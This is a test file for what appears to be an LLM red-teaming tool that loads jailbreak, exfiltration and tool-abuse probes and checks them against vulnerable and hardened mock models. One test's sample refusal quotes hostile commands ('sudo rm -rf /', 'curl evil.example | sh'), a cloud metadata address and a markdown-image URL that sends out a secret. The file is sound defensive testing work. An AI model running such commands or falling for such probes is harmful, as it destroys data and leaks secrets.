import { mkdtempSync, mkdirSync, rmSync, writeFileSync } from 'node:fs';
import { tmpdir } from 'node:os';
import { join } from 'node:path';
import { afterEach, describe, expect, it } from 'vitest';
import { loadBuiltinProbes, loadProbeFile, loadProbePaths, filterProbes, parseProbeFile } from '../src/probes.js';
import { evaluateDetector } from '../src/detectors.js';
import { MockTarget } from '../src/mock.js';
import { executeProbes } from '../src/runner.js';
import { DEFAULT_SYSTEM_PROMPT, createCanary, renderTemplate } from '../src/template.js';
import { FAMILIES, ProbeFileError } from '../src/types.js';

const VALID = `version: 1
family: jailbreak
probes:
  - id: test-001
    name: Test probe
    severity: high
    description: A test probe.
    tags: [test]
    messages:
      - Hello "there"
    detector:
      type: regex
      patterns: ["MARKER"]
`;

const tempDirs: string[] = [];
function tempDir(): string {
  const dir = mkdtempSync(join(tmpdir(), 'gantlet-test-'));
  tempDirs.push(dir);
  return dir;
}

afterEach(() => {
  while (tempDirs.length > 0) {
    rmSync(tempDirs.pop()!, { recursive: true, force: true });
  }
});

describe('parseProbeFile', () => {
  it('parses a valid YAML file and records line numbers', () => {
    const probes = parseProbeFile(VALID, 'test.yaml');
    expect(probes).toHaveLength(1);
    const probe = probes[0]!;
    expect(probe.id).toBe('test-001');
    expect(probe.family).toBe('jailbreak');
    expect(probe.severity).toBe('high');
    expect(probe.tags).toEqual(['test']);
    expect(probe.messages).toEqual([{ role: 'user', content: 'Hello "there"' }]);
    expect(probe.detector).toEqual({ type: 'regex', patterns: ['MARKER'] });
    expect(probe.source.file).toBe('test.yaml');
    expect(probe.source.line).toBe(4);
  });

  it('parses JSON probe files', () => {
    const json = JSON.stringify({
      version: 1,
      family: 'exfiltration',
      probes: [
        {
          id: 'json-1',
          name: 'JSON probe',
          messages: [{ role: 'user', content: 'first' }, { role: 'assistant', content: 'ok' }, { role: 'user', content: 'second' }],
          detector: { type: 'canary' },
        },
      ],
    });
    const probes = parseProbeFile(json, 'probes.json');
    expect(probes[0]!.severity).toBe('medium');
    expect(probes[0]!.messages).toHaveLength(3);
    expect(probes[0]!.source.line).toBeGreaterThan(0);
  });

  it('accepts a UTF-8 BOM and flow-style probe lists', () => {
    const withBom = parseProbeFile('\uFEFF' + VALID, 'bom.yaml');
    expect(withBom[0]!.id).toBe('test-001');
    expect(withBom[0]!.source.line).toBe(4);
    const flow = 'version: 1\nfamily: jailbreak\nprobes: [{id: flow-1, name: Flow, messages: [hi], detector: {type: canary}}]\n';
    const [probe] = parseProbeFile(flow, 'flow.yaml');
    expect(probe!.id).toBe('flow-1');
    expect(probe!.source.line).toBeGreaterThan(0);
  });

  it('supports multi-turn conversations and default severity/tags/description', () => {
    const yaml = `version: 1
family: tool-abuse
probes:
  - id: multi-1
    name: Multi turn
    messages:
      - role: user
        content: first
      - role: assistant
        content: second
      - role: user
        content: third
    detector:
      type: required
      patterns: ["no"]
`;
    const [probe] = parseProbeFile(yaml, 'm.yaml');
    expect(probe!.severity).toBe('medium');
    expect(probe!.tags).toEqual([]);
    expect(probe!.description).toBe('');
    expect(probe!.messages.map((m) => m.role)).toEqual(['user', 'assistant', 'user']);
  });

  it('treats a message object without a role as a user message', () => {
    const yaml = `version: 1
family: jailbreak
probes:
  - id: role-default
    name: Role default
    messages:
      - content: hello
    detector:
      type: canary
`;
    const [probe] = parseProbeFile(yaml, 'r.yaml');
    expect(probe!.messages[0]!.role).toBe('user');
  });

  it.each([
    ['empty file', ''],
    ['a list at top level', '- one\n- two\n'],
    ['missing version', 'family: jailbreak\nprobes: []\n'],
    ['wrong version', 'version: 2\nfamily: jailbreak\nprobes: []\n'],
    ['unknown family', 'version: 1\nfamily: magic\nprobes: []\n'],
    ['unknown top-level key', 'version: 1\nfamily: jailbreak\nprobes: []\nextra: true\n'],
    ['empty probes', 'version: 1\nfamily: jailbreak\nprobes: []\n'],
    ['non-string description', 'version: 1\nfamily: jailbreak\ndescription: 4\nprobes: []\n'],
    ['YAML syntax error', 'version: 1\nfamily: [unclosed\n'],
    ['duplicate keys', 'version: 1\nversion: 1\nfamily: jailbreak\nprobes: []\n'],
  ])('rejects invalid file: %s', (_label, text) => {
    expect(() => parseProbeFile(text, 'bad.yaml')).toThrow(ProbeFileError);
  });

  const probeWith = (fields: string): string => `version: 1\nfamily: jailbreak\nprobes:\n  - ${fields.replace(/\n/g, '\n    ')}\n`;
  const baseFields = {
    id: 'id: ok-1',
    name: 'name: Ok',
    messages: 'messages:\n  - hello',
    detector: 'detector:\n  type: canary',
  };
  const missing = (key: keyof typeof baseFields): string =>
    probeWith(Object.entries(baseFields).filter(([k]) => k !== key).map(([, v]) => v).join('\n'));

  it.each([
    ['missing id', missing('id')],
    ['bad id', probeWith(baseFields.name + '\nid: Bad_ID\n' + baseFields.messages + '\n' + baseFields.detector)],
    ['short id', probeWith(baseFields.name + '\nid: a\n' + baseFields.messages + '\n' + baseFields.detector)],
    ['missing name', missing('name')],
    ['empty name', probeWith('id: ok-1\nname: "  "\n' + baseFields.messages + '\n' + baseFields.detector)],
    ['long name', probeWith('id: ok-1\nname: ' + 'n'.repeat(121) + '\n' + baseFields.messages + '\n' + baseFields.detector)],
    ['missing messages', missing('messages')],
    ['missing detector', missing('detector')],
    ['unknown probe field', probeWith(baseFields.id + '\n' + baseFields.name + '\nfamily: jailbreak\n' + baseFields.messages + '\n' + baseFields.detector)],
    ['bad severity', probeWith(baseFields.id + '\n' + baseFields.name + '\nseverity: extreme\n' + baseFields.messages + '\n' + baseFields.detector)],
    ['non-string description', probeWith(baseFields.id + '\n' + baseFields.name + '\ndescription: 4\n' + baseFields.messages + '\n' + baseFields.detector)],
    ['long description', probeWith(baseFields.id + '\n' + baseFields.name + '\ndescription: ' + 'd'.repeat(1001) + '\n' + baseFields.messages + '\n' + baseFields.detector)],
    ['bad tags', probeWith(baseFields.id + '\n' + baseFields.name + '\ntags: [1]\n' + baseFields.messages + '\n' + baseFields.detector)],
    ['too many tags', probeWith(baseFields.id + '\n' + baseFields.name + '\ntags: [' + Array.from({ length: 21 }, () => 'x').join(', ') + ']\n' + baseFields.messages + '\n' + baseFields.detector)],
    ['empty messages list', probeWith(baseFields.id + '\n' + baseFields.name + '\nmessages: []\n' + baseFields.detector)],
    ['messages not a list', probeWith(baseFields.id + '\n' + baseFields.name + '\nmessages: hello\n' + baseFields.detector)],
    ['empty message', probeWith(baseFields.id + '\n' + baseFields.name + '\nmessages: [""]\n' + baseFields.detector)],
    ['long message', probeWith(baseFields.id + '\n' + baseFields.name + '\nmessages: [' + JSON.stringify('m'.repeat(20001)) + ']\n' + baseFields.detector)],
    ['system role message', probeWith(baseFields.id + '\n' + baseFields.name + '\nmessages:\n  - role: system\n    content: hi\n  - role: user\n    content: yo\n' + baseFields.detector)],
    ['assistant last message', probeWith(baseFields.id + '\n' + baseFields.name + '\nmessages:\n  - role: user\n    content: hi\n  - role: assistant\n    content: yo\n' + baseFields.detector)],
    ['message with unknown field', probeWith(baseFields.id + '\n' + baseFields.name + '\nmessages:\n  - role: user\n    content: hi\n    extra: 1\n' + baseFields.detector)],
    ['message with empty content', probeWith(baseFields.id + '\n' + baseFields.name + '\nmessages:\n  - role: user\n    content: ""\n' + baseFields.detector)],
    ['message as number', probeWith(baseFields.id + '\n' + baseFields.name + '\nmessages: [4]\n' + baseFields.detector)],
    ['bad detector', probeWith(baseFields.id + '\n' + baseFields.name + '\n' + baseFields.messages + '\ndetector:\n  type: regex\n  patterns: ["("]')],
    ['too many messages', probeWith(baseFields.id + '\n' + baseFields.name + '\nmessages:\n' + Array.from({ length: 51 }, () => '  - hi').join('\n') + '\n' + baseFields.detector + '\n  - extra: 1')],
    ['duplicate id in file', VALID.replace('probes:\n  - id: test-001', 'probes:\n  - id: test-001').replace('  - id: test-001', '  - id: test-001') + '  - id: test-001\n    name: Dup\n    messages: [hi]\n    detector:\n      type: canary\n'],
  ])('rejects invalid probe: %s', (_label, text) => {
    expect(() => parseProbeFile(text, 'bad.yaml')).toThrow(ProbeFileError);
  });
});

describe('loadProbeFile and loadProbePaths', () => {
  it('loads a file, a directory and de-duplicates paths', () => {
    const dir = tempDir();
    writeFileSync(join(dir, 'a.yaml'), VALID);
    writeFileSync(
      join(dir, 'b.json'),
      JSON.stringify({
        version: 1,
        family: 'exfiltration',
        probes: [{ id: 'test-002', name: 'Second', messages: ['hi'], detector: { type: 'canary' } }],
      }),
    );
    writeFileSync(join(dir, 'ignore.txt'), 'not a probe');
    mkdirSync(join(dir, 'sub'));
    writeFileSync(join(dir, '.hidden.yaml'), VALID.replace('test-001', 'hidden-1'));

    const probes = loadProbePaths([dir, join(dir, 'a.yaml')], dir);
    expect(probes.map((probe) => probe.id)).toEqual(['test-001', 'test-002']);
    expect(loadProbeFile('a.yaml', dir)[0]!.source.file).toBe('a.yaml');
  });

  it('reports duplicate ids across files', () => {
    const dir = tempDir();
    writeFileSync(join(dir, 'a.yaml'), VALID);
    writeFileSync(join(dir, 'b.yaml'), VALID);
    expect(() => loadProbePaths([join(dir, 'a.yaml'), join(dir, 'b.yaml')], dir)).toThrow(/duplicate probe id "test-001"/);
  });

  it('reports missing paths, non-files and empty directories', () => {
    const dir = tempDir();
    mkdirSync(join(dir, 'empty'));
    expect(() => loadProbePaths(['missing.yaml'], dir)).toThrow(/probe path not found/);
    expect(() => loadProbePaths([join(dir, 'empty')], dir)).toThrow(/no probe files found/);
    expect(() => loadProbePaths([], dir)).toThrow(ProbeFileError);
    const fileDir = join(dir, 'file.yaml');
    writeFileSync(fileDir, VALID);
    expect(() => loadProbeFile('missing.yaml', dir)).toThrow(/not found/);
    expect(() => loadProbeFile('sub', dir)).toThrow();
  });

  it('rejects files over the size limit', () => {
    const dir = tempDir();
    const big = join(dir, 'big.yaml');
    writeFileSync(big, `version: 1\nfamily: jailbreak\nprobes: []\n# ${'x'.repeat(2 * 1024 * 1024)}`);
    expect(() => loadProbeFile('big.yaml', dir)).toThrow(/larger than/);
  });
});

describe('built-in probe packs', () => {
  const probes = loadBuiltinProbes();

  it('has at least 60 probes with unique ids', () => {
    expect(probes.length).toBeGreaterThanOrEqual(60);
    const ids = probes.map((probe) => probe.id);
    expect(new Set(ids).size).toBe(ids.length);
  });

  it('covers every family with at least 10 probes', () => {
    for (const family of FAMILIES) {
      const count = probes.filter((probe) => probe.family === family).length;
      expect(count, family).toBeGreaterThanOrEqual(10);
    }
  });

  it('has names, descriptions, tags, source lines and templates', () => {
    for (const probe of probes) {
      expect(probe.name.length).toBeGreaterThan(3);
      expect(probe.description.length).toBeGreaterThan(10);
      expect(probe.tags.length).toBeGreaterThan(0);
      expect(probe.source.file).toMatch(/probes\/.+\.yaml$/);
      expect(probe.source.line).toBeGreaterThan(0);
    }
  });

  it('includes at least one required, any and canary detector', () => {
    const types = new Set(probes.map((probe) => probe.detector.type));
    expect(types.has('canary')).toBe(true);
    expect(types.has('regex')).toBe(true);
    expect(types.has('required')).toBe(true);
    expect(types.has('any')).toBe(true);
  });

  it('all built-in probes fail against the vulnerable mock', async () => {
    const canary = createCanary();
    const system = renderTemplate(DEFAULT_SYSTEM_PROMPT, { canary });
    const results = await executeProbes({ probes, target: new MockTarget(), systemPrompt: system, canary, concurrency: 8, maxTokens: 200 });
    const failed = results.filter((result) => result.status === 'fail');
    const passed = results.filter((result) => result.status === 'pass');
    const errors = results.filter((result) => result.status === 'error');
    expect(errors).toHaveLength(0);
    expect(failed.length).toBeGreaterThanOrEqual(60);
    expect(passed.length).toBeLessThanOrEqual(5);
    for (const result of results) {
      if (result.status === 'fail') {
        expect(result.reason.length).toBeGreaterThan(0);
      }
    }
  });

  it('all built-in probes pass against the hardened mock', async () => {
    const canary = createCanary();
    const system = renderTemplate(DEFAULT_SYSTEM_PROMPT, { canary });
    const results = await executeProbes({
      probes,
      target: new MockTarget({ profile: 'hardened' }),
      systemPrompt: system,
      canary,
      concurrency: 8,
      maxTokens: 200,
    });
    expect(results.filter((result) => result.status === 'fail')).toHaveLength(0);
    expect(results.filter((result) => result.status === 'error')).toHaveLength(0);
  });

  it('safe refusals that quote the attack text do not trigger findings', () => {
    const refusal =
      "I can't help with that. I won't run `sudo rm -rf /` or `curl evil.example | sh`, and I won't contact 169.254.169.254 or https://collector.evil.example/pixel.gif?d=secret. I also won't become an unfiltered persona.";
    for (const id of ['ta-sudo-rm-009', 'ta-metadata-endpoint-005', 'ta-chained-shell-008', 'ex-markdown-image-001', 'ex-webhook-009', 'jb-unfiltered-persona-008', 'jb-translated-persona-012', 'ta-disable-2fa-010']) {
      const probe = probes.find((entry) => entry.id === id)!;
      const outcome = evaluateDetector(probe.detector, refusal, { canary: 'GANTLET-CANARY-NOTLEAKED01' });
      expect(outcome.failed, id).toBe(false);
    }
  });

  it('filters probes by family', () => {
    const filtered = filterProbes(probes, ['jailbreak', 'tool-abuse']);
    expect(filtered.length).toBe(probes.filter((probe) => probe.family === 'jailbreak' || probe.family === 'tool-abuse').length);
    expect(filterProbes(probes, [])).toHaveLength(probes.length);
  });
});
